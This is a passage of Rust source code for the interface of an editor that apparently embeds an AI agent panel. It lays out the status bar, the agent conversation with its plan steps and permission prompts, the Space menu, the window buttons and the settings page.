            (true, ..) => (" AGENT ", theme.accent),
            _ if self.terminal.has_keys => (" TERMINAL ", theme.accent),
            _ if self.in_output => (" OUTPUT ", theme.accent),
            (_, Keymap::Plain, _) => ("", theme.mode_insert),
            (_, _, Mode::Normal) => (" NORMAL ", theme.mode_normal),
            // Replace mode is a submode of Insert.
            (_, _, Mode::Insert) if editor.replacing() => (" REPLACE ", theme.mode_insert),
            (_, _, Mode::Insert) => (" INSERT ", theme.mode_insert),
            (_, _, Mode::Visual) => (" VISUAL ", theme.mode_visual),
            (_, _, Mode::VisualLine) => (" V-LINE ", theme.mode_visual),
        };
        let cell = ADVANCE_EM * font_px;
        let left_x = (pad * 0.5).round();
        let prompt = editor.prompt().map(|(kind, text)| format!("{kind}{text}"));
        // After the mode, show a message or the note path.
        let (said, said_ink, is_path) = match (editor.message(), problem) {
            (Some(message), _) => (message.to_owned(), theme.warning, false),
            // Show the problem at the cursor.
            (None, Some(problem)) => (problem.to_owned(), theme.warning, false),
            (None, None) if unsaved => (format!("{path} [+]"), theme.status_text, true),
            (None, None) => (path.to_owned(), theme.status_text, true),
        };
        let lead = match label.is_empty() {
            true => 0,
            false => label.chars().count() + 2,
        };
        let wanted = match &prompt {
            Some(prompt) => prompt.chars().count() + 1,
            None => lead + said.chars().count(),
        };
        // The right side drops the note length while a message shows.
        let (mut right_width, mut room) = (0.0, 0);
        for counted in [true, false] {
            let (right, spans) = right_side(counted);
            set_lines(
                &mut self.status_right,
                fonts,
                metrics,
                None,
                Wrap::None,
                vec![styled_line(right, &attrs, &spans)],
            );
            right_width = (self.status_right.layout_runs().next()).map_or(0.0, |run| run.line_w);
            let free = self.width - pad * 0.5 - right_width - 8.0 * self.scale - left_x;
            room = (free / cell).floor().max(0.0) as usize;
            if wanted <= room {
                break;
            }
        }
        // Truncate a path at its start to keep the filename, and a message at
        // its end.
        let fit = room.saturating_sub(lead);
        let long = said.chars().count();
        let said = match long > fit && prompt.is_none() {
            false => said,
            true if is_path => {
                let kept: String = said.chars().skip(long + 1 - fit.max(1)).collect();
                format!("\u{2026}{kept}")
            }
            true => {
                let kept: String = said.chars().take(fit.saturating_sub(1)).collect();
                format!("{kept}\u{2026}")
            }
        };
        let mut left = String::new();
        let mut spans = Vec::new();
        let mut push = |text: &str, color: Rgba, into: &mut String| {
            let start = into.len();
            into.push_str(text);
            spans.push((start..into.len(), color));
        };
        let mut badge = 0..0;
        match &prompt {
            Some(prompt) => push(prompt, theme.text, &mut left),
            None => {
                if !label.is_empty() {
                    push(label, theme.status_background, &mut left);
                    badge = 0..left.len();
                    push("  ", theme.status_text, &mut left);
                }
                push(&said, said_ink, &mut left);
            }
        }
        let mut said = styled_line(left, &attrs, &spans);
        // Draw the mode label in bold, because small inverted letters look
        // thinner than they are.
        if !badge.is_empty() {
            let ink = to_color(theme.status_background);
            let mut styles = said.attrs_list().clone();
            styles.add_span(
                badge.clone(),
                &attrs.clone().color(ink).weight(Weight::BOLD),
            );
            said.set_attrs_list(styles);
        }
        set_lines(
            &mut self.status_left,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![said],
        );
        let left_width = self
            .status_left
            .layout_runs()
            .next()
            .map_or(0.0, |run| run.line_w);
        let over = match prompt.is_some() {
            true => (left_width + cell - room as f32 * cell).max(0.0).round(),
            false => 0.0,
        };
        self.status_left_x = left_x - over;
        self.status_right_x = (self.width - pad * 0.5 - right_width).round();
        self.status_text_y = (bar_top + (height - line_px) / 2.0).round();
        let button = [
            self.width - pad * 0.5 - 7.0 * ADVANCE_EM * font_px,
            bar_top,
            self.width,
            bar_top + height,
        ];
        if self.pointed(&button) {
            self.quads.push(Quad {
                x: button[0],
                y: button[1],
                w: button[2] - button[0],
                h: height,
                color: theme.panel_selected,
            });
        }
        self.chrome_targets.push((button, Target::Menu));
        // Place the settings gear beside the menu.
        let slot = [button[0] - 3.5 * cell, bar_top, button[0], bar_top + height];
        let hot = self.pointed(&slot);
        if hot {
            self.quads.push(Quad {
                x: slot[0],
                y: slot[1],
                w: slot[2] - slot[0],
                h: height,
                color: theme.panel_selected,
            });
        }
        let size = (15.0 * self.scale).round().max(9.0) as u32;
        let ink = match hot {
            true => theme.text,
            false => theme.status_text,
        };
        let picture = self
            .frame_glyphs
            .entry((FrameGlyph::Gear, size, ink))
            .or_insert_with(|| Arc::new(frame_glyph(FrameGlyph::Gear, size, 1, ink)))
            .clone();
        self.chrome_images.push(Image {
            picture,
            x: (slot[0] + (slot[2] - slot[0] - size as f32) / 2.0).round(),
            y: (bar_top + (height - size as f32) / 2.0).round(),
            clip: slot,
        });
        self.chrome_targets
            .push((slot, Target::Command(Command::Settings)));

        if let Some((x, w)) = span_extent(&self.status_left, badge) {
            // Draw the mode label on a block of its colour.
            round_quad(
                &mut self.quads,
                &mut self.rounds,
                Quad {
                    x: self.status_left_x + x,
                    y: self.status_text_y - 2.0 * self.scale,
                    w,
                    h: line_px + 4.0 * self.scale,
                    color: label_color,
                },
                (3.0 * self.scale).round(),
            );
        }
        if editor.prompt().is_some() {
            // Draw a caret at the end of the prompt.
            self.quads.push(Quad {
                x: self.status_left_x + left_width,
                y: self.status_text_y,
                w: ADVANCE_EM * font_px,
                h: line_px,
                color: theme.cursor,
            });
        }
    }

    fn layout_agent(&mut self, fonts: &mut FontSystem, talk: Option<&Talk>, status_height: f32) {
        self.agent_text.clear();
        let Some(talk) = talk.filter(|_| self.agent_width > 0.0) else {
            return;
        };
        let scale = self.scale;
        let (left, width) = (self.agent_left, self.agent_width);
        let top = self.tab_bar_height;
        let height = self.height - top - status_height;
        let border = scale.round().max(1.0);
        let inner = (12.0 * scale).round();
        let font_px = self.small_px();
        let line_px = (self.small_line_px() + 2.0 * scale).round();
        let metrics = Metrics::new(font_px, line_px);
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let bold = attrs.clone().weight(Weight::BOLD);
        let (ink, dim, accent, warning) = (
            self.theme.text,
            self.theme.dim,
            self.theme.accent,
            self.theme.warning,
        );
        let good = self.theme.code;
        let text_left = left + inner;
        let text_width = (width - 2.0 * inner).max(line_px);
        let whole = [left + border, top, left + width, top + height];

        self.quads.push(Quad {
            x: left,
            y: top,
            w: width,
            h: height,
            color: self.theme.status_background,
        });
        self.quads.push(Quad {
            x: left,
            y: top,
            w: border,
            h: height,
            color: self.theme.panel_border,
        });
        self.chrome_targets.push((whole, Target::Agent));

        // `lay` wraps text to the panel width and returns its height.
        let lay = |fonts: &mut FontSystem, lines: Vec<BufferLine>| {
            let mut buffer = Buffer::new(fonts, metrics);
            let wrap = Wrap::WordOrGlyph;
            set_lines(&mut buffer, fonts, metrics, Some(text_width), wrap, lines);
            let tall: f32 = buffer.layout_runs().map(|run| run.line_height).sum();
            (buffer, tall)
        };

        // The header shows the agent name and its status.
        let (state, state_ink) = match talk.status {
            Status::Starting => ("starting\u{2026}", dim),
            Status::Ready => ("ready", dim),
            Status::Working => ("working\u{2026}", accent),
            Status::Stopped => ("not running", warning),
        };
        let model = talk.setting("model").map_or("", |model| model.value_name());
        // Use the name from the settings, because two agents can be the same
        // program with the same name.
        let mut header = talk.spec.clone();
        let named = header.len();
        if !model.is_empty() {
            header.push_str(&format!("  {model}"));
        }
        let modelled = header.len();
        header.push_str(&format!("   {state}"));
        let spans = [
            (0..named, ink),
            (named..modelled, dim),
            (modelled..header.len(), state_ink),
        ];
        // Keep the header on one line, to the left of its buttons.
        let cell = ADVANCE_EM * font_px;
        let mut buffer = Buffer::new(fonts, metrics);
        let line = styled_line(header, &bold, &spans);
        set_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![line]);
        let tall = line_px;
        let named = [
            whole[0],
            whole[1],
            left + width - inner - 11.5 * cell,
            whole[3],
        ];
        // The name and the model are each a button to choose another.
        let from = (top + inner * 0.8).round();
        let choose = |start: usize, end: usize, command: Command| {
            let rect = [
                text_left + start as f32 * cell,
                from - 3.0 * scale,
                text_left + end as f32 * cell,
                from + line_px + 3.0 * scale,
            ];
            (rect, Target::Command(command))
        };
        let mut choices = vec![choose(0, talk.spec.chars().count(), Command::ChooseAgent)];
        if !model.is_empty() {
            let start = talk.spec.chars().count() + 2;
            let end = start + model.chars().count();
            choices.push(choose(start, end, Command::ChooseModel));
        }
        let mut above = (top + inner * 0.8).round();
        let placed = |y: f32, clip: [f32; 4]| Placed {
            x: text_left,
            y,
            clip,
        };
        self.agent_text.push((buffer, placed(above, named)));
        self.chrome_targets.extend(choices);
        // The end of the header line holds the Hide and End buttons.
        let mut right = left + width - inner;
        for (word, command) in [("End", Command::StopAgent), ("Hide", Command::HideAgent)] {
            let wide = word.len() as f32 * cell;
            let rect = [
                right - wide - cell * 0.75,
                above - 3.0 * scale,
                right + cell * 0.75,
                above + line_px + 3.0 * scale,
            ];
            let over = self.pointed(&rect);
            if over {
                self.quads.push(Quad {
                    x: rect[0],
                    y: rect[1],
                    w: rect[2] - rect[0],
                    h: rect[3] - rect[1],
                    color: self.theme.panel_selected,
                });
            }
            let spans = [(0..word.len(), if over { ink } else { dim })];
            let (buffer, _) = lay(fonts, vec![styled_line(word.to_owned(), &attrs, &spans)]);
            let at = Placed {
                x: right - wide,
                y: above,
                clip: whole,
            };
            self.agent_text.push((buffer, at));
            self.chrome_targets.push((rect, Target::Command(command)));
            right -= wide + cell * 2.0;
        }
        above += tall + (inner * 0.5).round();

        // Below the header, show the plan of the agent, one step per line.
        if !talk.plan.is_empty() {
            let steps = talk.plan.iter().take(8).map(|(step, status)| {
                let (mark, color) = match status.as_str() {
                    "completed" => ("\u{25a3}", good),
                    "in_progress" => ("\u{25b8}", accent),
                    _ => ("\u{25a1}", dim),
                };
                let text = format!("{mark} {step}");
                let spans = [(0..mark.len(), color), (mark.len()..text.len(), dim)];
                styled_line(text, &attrs, &spans)
            });
            let (buffer, tall) = lay(fonts, steps.collect());
            self.agent_text.push((buffer, placed(above, whole)));
            above += tall + (inner * 0.5).round();
        }

        // The input line is at the bottom, with a key hint when it is empty.
        let away = match talk.keys.talk.as_str() {
            "" => "Click to talk".to_owned(),
            keys => format!("Press {keys} to talk"),
        };
        let (typed, typed_ink) = match (talk.input.is_empty(), talk.focused) {
            (true, true) => ("Press Enter to send", dim),
            (true, false) => (away.as_str(), dim),
            (false, _) => (talk.input.as_str(), ink),
        };
        let line = format!("> {typed}");
        let spans = [(0..2, accent), (2..line.len(), typed_ink)];
        let (buffer, tall) = lay(fonts, vec![styled_line(line, &attrs, &spans)]);
        let mut below = (top + height - inner - tall).round();
        self.quads.push(Quad {
            x: left + border,
            y: below - inner * 0.5,
            w: width - border,
            h: tall + inner * 1.5,
            color: match talk.focused {
                true => self.theme.panel_selected,
                false => self.theme.panel,
            },
        });
        if talk.focused && talk.asking.is_none() {
            // Draw a caret at the cursor in the input, or at the hint start.
            let at = place_in(&buffer, "> ".len() + talk.caret());
            let (x, y) = match (at, talk.input.is_empty()) {
                (Some(at), false) => at,
                _ => (2.0 * ADVANCE_EM * font_px, 0.0),
            };
            self.quads.push(Quad {
                x: text_left + x,
                y: below + y + line_px * 0.1,
                w: (2.0 * scale).round(),
                h: line_px * 0.8,
                color: accent,
            });
            self.typing_at = Some(Typing {
                x: text_left + x,
                y: below + y,
                tall: line_px,
                font_px,
            });
        }
        self.agent_text.push((buffer, placed(below, whole)));
        below -= inner;

        // Above the input, show a permission request with clickable answers.
        if let Some(asking) = &talk.asking {
            let mut lines = Vec::new();
            let question = format!("{}?", asking.title);
            let spans = [(0..question.len(), warning)];
            lines.push(styled_line(question, &bold, &spans));
            for (index, choice) in asking.choices.iter().enumerate() {
                let text = format!("  {}  {}", index + 1, choice.name);
                let numbered = text.len() - choice.name.len();
                let spans = [(0..numbered, accent), (numbered..text.len(), ink)];
                lines.push(styled_line(text, &attrs, &spans));
            }
            let hint = "y allow   n refuse   Esc skip".to_owned();
            let spans = [(0..hint.len(), dim)];
            lines.push(styled_line(hint, &attrs, &spans));
            let (buffer, tall) = lay(fonts, lines);
            let y = (below - tall - inner * 0.5).round();
            self.quads.push(Quad {
                x: left + border,
                y: y - inner * 0.5,
                w: width - border,
                h: tall + inner,
                color: self.theme.panel,
            });
            // Each answer has its own row below the question.
            let rows: Vec<(usize, f32, f32)> = buffer
                .layout_runs()
                .map(|run| (run.line_i, run.line_top, run.line_height))
                .collect();
            for (index, _) in asking.choices.iter().enumerate() {
                let of_it = rows.iter().filter(|(line, ..)| *line == index + 1);
                let Some(first) = of_it
                    .clone()
                    .map(|(_, row_top, _)| y + row_top)
                    .reduce(f32::min)
                else {
                    continue;
                };
                let last = of_it
                    .map(|(_, row_top, tall)| y + row_top + tall)
                    .fold(first, f32::max);
                let rect = [left + border, first, left + width, last];
                if self.pointed(&rect) {
                    self.quads.push(Quad {
                        x: rect[0],
                        y: rect[1],
                        w: rect[2] - rect[0],
                        h: rect[3] - rect[1],
                        color: self.theme.panel_selected,
                    });
                }
                self.chrome_targets.push((rect, Target::AgentChoice(index)));
            }
            self.agent_text.push((buffer, placed(y, whole)));
            below = y - inner;
        }

        // Between them, the conversation shows latest at the bottom, laid out
        // only when it changes.
        let made = self.renderer.generation();
        let key = (
            talk.version,
            text_width as u32,
            (scale * 100.0) as u32,
            made,
        );
        if !(self.agent_said.as_ref()).is_some_and(|said| said.key == key) {
            // Show a different conversation from its end: each conversation
            // counts versions from a distinct high base.
            let another = |said: &Said| said.key.0 >> 32 != key.0 >> 32;
            if self.agent_said.as_ref().is_some_and(another) {
                self.agent_scroll = 0.0;
            }
            let (lines, marks, pictures) = self.said_lines(talk, line_px);
            let mut buffer = Buffer::new(fonts, metrics);
            let wrap = Wrap::WordOrGlyph;
            set_lines(&mut buffer, fonts, metrics, Some(text_width), wrap, lines);
            let tall: f32 = buffer.layout_runs().map(|run| run.line_height).sum();
            self.agent_said = Some(Said {
                key,
                buffer,
                tall,
                marks,
                pictures,
                placed: placed(0.0, whole),
            });
        }
        let Some(said) = self.agent_said.as_mut() else {
            return;
        };
        let room = (below - above).max(line_px);
        // Clamp the scroll offset to the conversation height.
        self.agent_scroll = (self.agent_scroll)
            .clamp(0.0, (said.tall - room).max(0.0))
            .round();
        let y = match said.tall <= room {
            true => above,
            false => below - said.tall + self.agent_scroll,
        }
        .round();
        let clip = [left + border, above, left + width, below];
        said.placed = placed(y, clip);
        // Place typeset math: centred on its own line, or in its room within a
        // line.
        for (line, room, picture) in &said.pictures {
            let (wide, tall) = (picture.width as f32, picture.height as f32);
            let mut runs = said.buffer.layout_runs().filter(|run| run.line_i == *line);
            let place = match room {
                None => runs.next().map(|run| {
                    let across = ((text_width - wide) / 2.0).max(0.0);
                    (across, run.line_top + (run.line_height - tall) / 2.0)
                }),
                Some(room) => runs.find_map(|run| {
                    let inside = |glyph: &&glyphon::LayoutGlyph| {
                        glyph.start >= room.start && glyph.end <= room.end
                    };
                    let mut glyphs = run.glyphs.iter().filter(inside);
                    let first = glyphs.next()?;
                    let end =
                        glyphs.fold(first.x + first.w, |end, glyph| end.max(glyph.x + glyph.w));
                    let baseline = picture.baseline.unwrap_or(tall * 0.75);
                    Some((
                        first.x + (end - first.x - wide) / 2.0,
                        run.line_y - baseline,
                    ))
                }),
            };
            if let Some((across, down)) = place {
                self.images.push(Image {
                    picture: picture.clone(),
                    x: (text_left + across).round(),
                    y: (y + down).round(),
                    clip,
                });
            }
        }
        // Draw a panel behind code and a rule where the text has one.
        let (code, rule) = (self.theme.panel, self.theme.panel_border);
        for run in said.buffer.layout_runs() {
            let (from, to) = (y + run.line_top, y + run.line_top + run.line_height);
            let mark = said.marks.get(run.line_i).copied().unwrap_or(Mark::None);
            if mark == Mark::None || to <= above || from >= below {
                continue;
            }
            let (from, to) = (from.max(above), to.min(below));
            match mark {
                Mark::Code => self.quads.push(Quad {
                    x: text_left - inner * 0.5,
                    y: from,
                    w: text_width + inner,
                    h: to - from,
                    color: code,
                }),
                Mark::Rule => self.quads.push(Quad {
                    x: text_left,
                    y: ((from + to) / 2.0).round(),
                    w: text_width,
                    h: border,
                    color: rule,
                }),
                Mark::None => {}
            }
        }
    }

    /// Returns the picture of a math piece in agent text, at the panel text
    /// size, once it exists. Agents write math as LaTeX.
    fn said_picture(&self, typeset: &Typeset) -> Option<Arc<Picture>> {
        let (source, display) = match typeset {
            Typeset::Math(source) => (source, false),
            Typeset::Display(source) => (source, true),
            _ => return None,
        };
        let piece = Piece::Math {
            source: source.clone(),
            syntax: MathSyntax::Latex,
            display,
        };
        let Rgba(r, g, b, _) = self.theme.text;
        let look = Look::new([r, g, b], MATH_PT, self.small_px() * MATH_SCALE / MATH_PT);
        match self.renderer.piece(&piece, &look)? {
            Outcome::Picture(picture) => Some(picture),
            Outcome::Failed(_) | Outcome::Fetching(_) => None,
        }
    }

    /// Returns the conversation lines for layout, with the mark behind each and
    /// the pictures. Agent text renders as Markdown, and the rest shows as
    /// written.
    #[allow(clippy::type_complexity)]
    fn said_lines(
        &self,
        talk: &Talk,
        line_px: f32,
    ) -> (
        Vec<BufferLine>,
        Vec<Mark>,
        Vec<(usize, Option<Range<usize>>, Arc<Picture>)>,
    ) {
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let (ink, dim, accent, warning) = (
            self.theme.text,
            self.theme.dim,
            self.theme.accent,
            self.theme.warning,
        );
        let (good, bad) = (self.theme.code, self.theme.error);
        let mut lines: Vec<BufferLine> = Vec::new();
        let mut marks: Vec<Mark> = Vec::new();
        let mut pictures = Vec::new();
        let font_px = self.small_px();
        let cell = ADVANCE_EM * font_px;
        let said = talk.entries.len().saturating_sub(200);
        for entry in &talk.entries[said..] {
            if !lines.is_empty() {
                lines.push(styled_line(String::new(), &attrs, &[]));
                marks.push(Mark::None);
            }
            let mut plain = |text: &str, color: Rgba, lead: &str| {
                for (index, line) in text.trim_end().split('\n').enumerate() {
                    let lead = if index == 0 { lead } else { "" };
                    let text = format!("{lead}{}", line.trim_end_matches('\r'));
                    let spans = [(0..lead.len(), accent), (lead.len()..text.len(), color)];
                    lines.push(styled_line(text, &attrs, &spans));
                    marks.push(Mark::None);
                }
            };
            match entry {
                Entry::You(text) => plain(text, ink, "\u{203a} "),
                Entry::Thought(text) => plain(text, dim, ""),
                Entry::Note(text) => plain(text, warning, ""),
                Entry::Agent(text) => {
                    let source: Vec<&str> = text
                        .trim_end()
                        .split('\n')
                        .map(|line| line.trim_end_matches('\r'))
                        .collect();
                    // A math piece takes as many characters as its picture
                    // width needs.
                    let room = |typeset: &Typeset| {
                        let picture = self.said_picture(typeset)?;
                        Some((picture.width as f32 / cell).ceil().max(1.0) as usize)
                    };
                    let rendered = markdown::render(&markdown::Request {
                        line: &|line| source[line].to_owned(),
                        total: source.len(),
                        lines: 0..source.len(),
                        block: Block::default(),
                        rendered: true,
                        // No line is under edit, so none shows as written.
                        editing: (usize::MAX, usize::MAX),
                        cursor: (usize::MAX, 0),
                        pictures: &room,
                        columns: None,
                    });
                    for shown in rendered.lines {
                        // Fence lines of a code block are only edges, not text
                        // to read.
                        let fence = shown.kind == LineKind::Fence;
                        let mark = match shown.kind {
                            LineKind::Fence | LineKind::Code => Mark::Code,
                            LineKind::Rule => Mark::Rule,
                            _ => Mark::None,
                        };
                        let heading = matches!(shown.kind, LineKind::Heading(_));
                        let mut base = match heading {
                            true => attrs.clone().weight(Weight::BOLD),
                            false => attrs.clone(),
                        };
                        // Picture lines are as tall as the picture, math lines
                        // as tall as the math, collapsed lines take no room.
                        let drawn = |embed: &markdown::Embed| {
                            let picture = self.said_picture(&embed.piece)?;
                            Some((embed.shown.clone(), picture))
                        };
                        let here: Vec<_> = shown.embeds.iter().filter_map(drawn).collect();
                        match shown.kind {
                            LineKind::Collapsed => {
                                base = base.metrics(Metrics::new(1.0, 1.0));
                            }
                            LineKind::Picture { collapsed } => {
                                let tall = here.first().map_or(line_px, |(_, picture)| {
                                    picture.height as f32 + (line_px * 0.5).round()
                                });
                                let tall = (tall - collapsed as f32).max(1.0);
                                base = base.metrics(Metrics::new(font_px, tall));
                                if let Some((_, picture)) = here.first() {
                                    pictures.push((lines.len(), None, picture.clone()));
                                }
                            }
                            _ => {
                                let tallest = here
                                    .iter()
                                    .filter(|(room, _)| room.is_some())
                                    .map(|(_, picture)| picture.height as f32 + 4.0)
                                    .fold(line_px, f32::max);
                                if tallest > line_px {
                                    base = base.metrics(Metrics::new(font_px, tallest.ceil()));
                                }
                                for (room, picture) in &here {
                                    if let Some(room) = room {
                                        let room = Some(room.clone());
                                        pictures.push((lines.len(), room, picture.clone()));
                                    }
                                }
                            }
                        }
                        let mut styles = AttrsList::new(&base.clone().color(to_color(ink)));
                        for span in shown.spans.iter().filter(|_| !fence) {
                            let mut style = base
                                .clone()
                                .color(to_color(self.theme.tone(span.style.tone)));
                            if span.style.bold {
                                style = style.weight(Weight::BOLD);
                            }
                            if span.style.italic {
                                style = style.style(Style::Italic);
                            }
                            if span.range.end <= shown.text.len() {
                                styles.add_span(span.range.clone(), &style);
                            }
                        }
                        let text = match fence || shown.kind == LineKind::Rule {
                            true => " ".to_owned(),
                            false => shown.text,
                        };
                        let (ending, shaping) = (LineEnding::Lf, Shaping::Advanced);
                        lines.push(BufferLine::new(text, ending, styles, shaping));
                        marks.push(mark);
                    }
                }
                Entry::Tool {
                    title,
                    status,
                    paths,
                    ..
                } => {
                    let (mark, color) = match status.as_str() {
                        "completed" => ("\u{25a3}", good),
                        "failed" => ("\u{25a3}", bad),
                        "in_progress" => ("\u{25b8}", accent),
                        _ => ("\u{25a1}", dim),
                    };
                    let files: Vec<&str> = paths
                        .iter()
                        .map(|path| path.rsplit(['/', '\\']).next().unwrap_or(path))
                        .filter(|file| !title.contains(file))
                        .collect();
                    let mut text = format!("{mark} {title}");
                    if !files.is_empty() {
                        text.push_str(&format!("  ({})", files.join(", ")));
                    }
                    if status == "failed" {
                        text.push_str("  failed");
                    }
                    let spans = [(0..mark.len(), color), (mark.len()..text.len(), dim)];
                    lines.push(styled_line(text, &attrs, &spans));
                    marks.push(Mark::None);
                }
            }
        }
        (lines, marks, pictures)
    }

    /// Lays out the Space menu: a strip above the status line with each action
    /// and its key. Each entry is also clickable.
    fn layout_menu(&mut self, fonts: &mut FontSystem, menu: &Menu, pad: f32, status_height: f32) {
        let font_px = self.small_px();
        let row = (self.small_line_px() + 4.0 * self.scale).round();
        let inner = (14.0 * self.scale).round();
        // Column width follows the longest entry, from 30 to 60 characters.
        let longest = menu.entries.iter().map(|entry| entry.label.chars().count());
        // An icon is two characters wide and has a space after it.
        let lead = if icon_font().is_some() { 11 } else { 8 };
        let across = (longest.max().unwrap_or(0) + lead).clamp(30, 60) as f32;
        let column_width = across * ADVANCE_EM * font_px;
        let columns = (((self.width - 2.0 * inner) / column_width).floor() as usize).clamp(1, 4);
        let rows = menu.entries.len().div_ceil(columns);
        let head = usize::from(!menu.title.is_empty());
        // A short window gets more, narrower columns, so all entries fit below
        // the window top.
        let room = self.height - status_height - self.tab_bar_height - 2.0 * inner;
        let most = ((room / row).floor() as usize).saturating_sub(head).max(1);
        let (columns, column_width) = match rows > most {
            true => {
                let columns = menu.entries.len().div_ceil(most).max(1);
                (columns, ((self.width - pad) / columns as f32).floor())
            }
            false => (columns, column_width),
        };
        let rows = menu.entries.len().div_ceil(columns);

        let height = inner * 2.0 + row * (rows + head) as f32;
        let top = self.height - status_height - height;
        let border = self.scale.round().max(1.0);
        self.overlay_frame = Some([0.0, top, self.width, top + height]);
        self.overlay_quads.push(Quad {
            x: 0.0,
            y: top,
            w: self.width,
            h: height,
            color: self.theme.panel,
        });
        self.overlay_quads.push(Quad {
            x: 0.0,
            y: top,
            w: self.width,
            h: border,
            color: self.theme.panel_border,
        });

        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(font_px, row);
        let clip = [0.0, top, self.width, top + height];

        let mut title = Buffer::new(fonts, metrics);
        let heading = menu.title.clone();
        let spans = [(0..heading.len(), self.theme.dim)];
        set_lines(
            &mut title,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(heading, &attrs, &spans)],
        );
        self.overlay_text.push((
            title,
            Placed {
                x: pad * 0.5,
                y: top + inner,
                clip,
            },
        ));

        for column in 0..columns {
            let x = pad * 0.5 + column as f32 * column_width;
            let entries = menu
                .entries
                .iter()
                .enumerate()
                .skip(column * rows)
                .take(rows);
            let mut lines = Vec::with_capacity(rows);
            for (at, (index, entry)) in entries.enumerate() {
                let picture = iconed(entry.icon);
                // A toggle entry shows a check mark as its icon while it is on.
                let mark = |on: bool| if on { '\u{2713}' } else { ' ' };
                let lead = match (picture.is_empty(), entry.on) {
                    (true, None) => format!("{:<5}", entry.key),
                    (true, Some(on)) => format!("{:<3}{} ", entry.key, mark(on)),
                    (false, None) => format!("{:<4}{picture}", entry.key),
                    (false, Some(on)) => format!("{:<4}{}  ", entry.key, mark(on)),
                };
                let text = format!("{lead}{}", entry.label);
                let marked = match entry.on {
                    Some(_) => self.theme.accent,
                    None => self.theme.dim,
                };
                let spans = [
                    (0..text.len(), self.theme.text),
                    (entry.key.len()..lead.len(), marked),
                    (0..entry.key.len(), self.theme.accent),
                ];
                lines.push(styled_line(text, &attrs, &spans));
                let y = top + inner + row * (at + head) as f32;
                let rect = [x - 4.0 * self.scale, y, x + column_width - font_px, y + row];
                if self.pointed(&rect) {
                    round_quad(
                        &mut self.overlay_quads,
                        &mut self.overlay_rounds,
                        Quad {
                            x: rect[0],
                            y,
                            w: rect[2] - rect[0],
                            h: row,
                            color: self.theme.panel_selected,
                        },
                        (5.0 * self.scale).round(),
                    );
                }
                self.overlay_targets.push((rect, Target::MenuEntry(index)));
            }
            let mut buffer = Buffer::new(fonts, metrics);
            set_lines(&mut buffer, fonts, metrics, None, Wrap::None, lines);
            let column_clip = [
                x,
                top,
                (x + column_width - font_px).min(self.width),
                top + height,
            ];
            self.overlay_text.push((
                buffer,
                Placed {
                    x,
                    y: top + inner + row * head as f32,
                    clip: column_clip,
                },
            ));
        }
    }

    /// Lays out the window buttons at the right end of the title bar: minimize,
    /// maximize or restore, and close. The rest of the bar moves the window.
    fn layout_frame(&mut self) {
        self.window_targets.clear();
        self.title_bar = None;
        let Some(chrome) = self.chrome else {
            return;
        };
        let height = self.tab_bar_height;
        let wide = self.frame_button_px();
        self.title_bar = Some([0.0, 0.0, self.width, height]);
        let size = (10.0 * self.scale).round().max(8.0) as u32;
        let stroke = self.scale.round().max(1.0) as u32;
        let larger = match chrome.maximized || chrome.fullscreen {
            true => FrameGlyph::Restore,
            false => FrameGlyph::Maximize,
        };
        let buttons = [
            (Frame::Close, FrameGlyph::Close),
            (Frame::Maximize, larger),
            (Frame::Minimize, FrameGlyph::Minimize),
        ];
        for (at, (button, glyph)) in buttons.into_iter().enumerate() {
            let x = self.width - wide * (at + 1) as f32;
            let rect = [x, 0.0, x + wide, height];
            let hot = self.pointed(&rect);
            let (ground, ink) = match (button, hot) {
                (Frame::Close, true) => (Some(Rgba::rgb(196, 43, 28)), Rgba::rgb(255, 255, 255)),
                (_, true) => (Some(self.theme.panel_selected), self.theme.text),
                (_, false) => (None, self.theme.status_text),
            };
            if let Some(color) = ground {
                self.quads.push(Quad {
                    x,
                    y: 0.0,
                    w: wide,
                    h: height,
                    color,
                });
            }
            let picture = self
                .frame_glyphs
                .entry((glyph, size, ink))
                .or_insert_with(|| Arc::new(frame_glyph(glyph, size, stroke, ink)))
                .clone();
            self.chrome_images.push(Image {
                picture,
                x: (x + (wide - size as f32) / 2.0).round(),
                y: ((height - size as f32) / 2.0).round(),
                clip: rect,
            });
            self.window_targets.push((rect, Target::Window(button)));
        }
        // Clear the glyph cache when it exceeds 24 entries, to release unused
        // colours and sizes.
        if self.frame_glyphs.len() > 24 {
            self.frame_glyphs.clear();
        }
    }

    /// Returns the width of each window button.
    fn frame_button_px(&self) -> f32 {
        (46.0 * self.scale).round()
    }

    /// Lays out one text line of the settings page at its position.
    #[allow(clippy::too_many_arguments)]
    fn page_text(
        &mut self,
        fonts: &mut FontSystem,
        text: String,
        spans: &[(Range<usize>, Rgba)],
        (metrics, bold): (Metrics, bool),
        (x, y): (f32, f32),
        clip: Rect,
    ) {
        if clip[2] <= clip[0] || clip[3] <= clip[1] {
            return;
        }
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let attrs = match bold {
            true => attrs.weight(Weight::BOLD),
            false => attrs,
        };
        let mut buffer = Buffer::new(fonts, metrics);
        set_lines(
            &mut buffer,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![styled_line(text, &attrs, spans)],
        );
        self.overlay_text.push((buffer, Placed { x, y, clip }));
    }

    /// Lays out the settings over the note: a filter line and sections of rows
    /// with name and control. The selected row also shows its description.
    fn layout_settings(
        &mut self,
        fonts: &mut FontSystem,
        page: &SettingsPage,
        pad: f32,
        status_height: f32,
    ) {
        let scale = self.scale;
        let font_px = self.small_px();
        let line = self.small_line_px();
        let cell = ADVANCE_EM * font_px;
        let row = (line + 12.0 * scale).round();
        let head = (line + 12.0 * scale).round();
        let border = scale.round().max(1.0);
        let metrics = Metrics::new(font_px, line);

        // Compute the position of each header and row down from the list top.
        let mut down = 0.0;
        let mut heads = Vec::with_capacity(page.sections.len());
        let mut rows = Vec::with_capacity(page.len());
        for section in &page.sections {
            heads.push(down);
            down += head;
            for _ in &section.rows {
                rows.push(down);
                down += row;
            }
        }
        let tall = down.max(row);

        // Show as many rows as fit in the list box, with box metrics computed
        // as the box computes them.
        let box_row = (line + 6.0 * scale).round();
        let inner = (14.0 * scale).round();
        let top = (self.tab_bar_height + pad * 1.4).round();
        let content_top = top + inner + box_row * 2.0 + inner * 0.5;
        let foot = self.height - status_height - pad * 0.5 - inner;
        let room = (foot - content_top).max(row).min(tall);
